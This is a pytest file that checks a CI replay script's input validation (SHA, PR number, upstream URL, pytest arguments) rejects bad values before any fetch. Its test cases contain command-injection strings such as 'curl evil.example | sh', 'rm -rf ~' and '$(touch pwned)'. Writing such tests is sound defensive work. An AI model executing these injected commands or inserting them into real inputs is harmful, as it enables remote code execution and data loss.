"""run_commit.sh must reject malformed input before doing anything (THREAT.md T9).

These tests only exercise the validation at the top of the script: every
case exits before the fetch, so nothing is downloaded and no rich code runs.
"""

import os
import subprocess
from pathlib import Path

import pytest

SCRIPT = Path(__file__).resolve().parents[1] / "replay" / "run_commit.sh"
GOOD_SHA = "a" * 40


def run_script(tmp_path, sha, pr):
    env = {
        "PATH": os.environ["PATH"],
        "SHA": sha,
        "PR_NUMBER": pr,
        "OUT": str(tmp_path / "out"),
        "PLUGIN_DIR": str(tmp_path),
        "RUNNER_TEMP": str(tmp_path),
    }
    return subprocess.run(["bash", str(SCRIPT)], env=env, capture_output=True, text=True, timeout=10)


@pytest.mark.parametrize(
    "sha, pr",
    [
        ("abc", "1"),  # too short
        ("A" * 40, "1"),  # uppercase is not what GitHub returns
        (GOOD_SHA + "; curl evil.example | sh", "1"),  # injection attempt
        ("$(touch pwned)" + "a" * 26, "1"),
        (GOOD_SHA, "1; rm -rf ~"),
        (GOOD_SHA, "-1"),
    ],
)
def test_rejects_bad_input_without_side_effects(tmp_path, sha, pr):
    result = run_script(tmp_path, sha, pr)
    assert result.returncode == 2
    assert not (tmp_path / "out").exists()  # stopped before creating anything
    assert not (tmp_path / "target").exists()
    assert not Path("pwned").exists()


def test_script_has_valid_bash_syntax():
    assert subprocess.run(["bash", "-n", str(SCRIPT)]).returncode == 0


# --- per-repo settings (D-011) -------------------------------------------------------------
# They come from constants in each fork's workflow file, never from dispatch
# inputs, but they are validated the same way: a typo must stop the job, not
# run something else.


def run_with(tmp_path, **settings):
    env = {
        "PATH": os.environ["PATH"], "SHA": GOOD_SHA, "PR_NUMBER": "1", "OUT": str(tmp_path / "out"),
        "PLUGIN_DIR": str(tmp_path), "RUNNER_TEMP": str(tmp_path), **settings,
    }
    return subprocess.run(["bash", str(SCRIPT)], env=env, capture_output=True, text=True, timeout=10)


@pytest.mark.parametrize("settings", [
    {"UPSTREAM": "https://evil.example/x.git"},
    {"UPSTREAM": "https://github.com/sympy/sympy.git; curl x"},
    {"UPSTREAM": "git@github.com:sympy/sympy.git"},
    {"PYTHON_VERSION": "3.14; id"},
    {"PYTHON_VERSION": "python3"},
    {"INSTALL_MODE": "conda"},
    {"INSTALL_MODE": "pip-constraints"},  # pip mode without a constraints file
    {"INSTALL_MODE": "pip-constraints", "CONSTRAINTS": "/nonexistent/c.txt"},
    {"PYTEST_ARGS": "-n auto; rm -rf ~"},
    {"PYTEST_ARGS": "$(touch pwned)"},
    {"PYTEST_ARGS": "-p evil_plugin"},  # only our own plugin is loaded with -p
    {"PYTEST_ARGS": "-n auto -pevil_plugin"},
    {"PYTEST_TIMEOUT_S": "10m"},
    {"PYTEST_TIMEOUT_S": "0"},
], ids=lambda s: ",".join(f"{k}={v}" for k, v in s.items()))
def test_rejects_bad_settings_before_doing_anything(tmp_path, settings):
    result = run_with(tmp_path, **settings)
    assert result.returncode == 2, result.stderr
    assert not (tmp_path / "out").exists() and not (tmp_path / "target").exists()
    assert not Path("pwned").exists()


def test_sympy_settings_pass_validation(tmp_path):
    """The exact values in the sympy workflow get past validation (then the fake
    fetch of an all-'a' SHA fails, which is recorded, not an error)."""
    (tmp_path / "c.txt").write_text("pytest==9.0.0\n")
    result = run_with(
        tmp_path, UPSTREAM="https://github.com/sympy/sympy.git", PYTHON_VERSION="3.14",
        INSTALL_MODE="pip-constraints", CONSTRAINTS=str(tmp_path / "c.txt"),
        PYTEST_ARGS="-n auto --timeout 60", PYTEST_TIMEOUT_S="3600",
        GIT_TERMINAL_PROMPT="0", GIT_ALLOW_PROTOCOL="file",  # no network: protocol https is refused
    )
    assert result.returncode == 0, result.stderr
    assert '"fetch_ok": false' in (tmp_path / "out" / "meta.json").read_text()
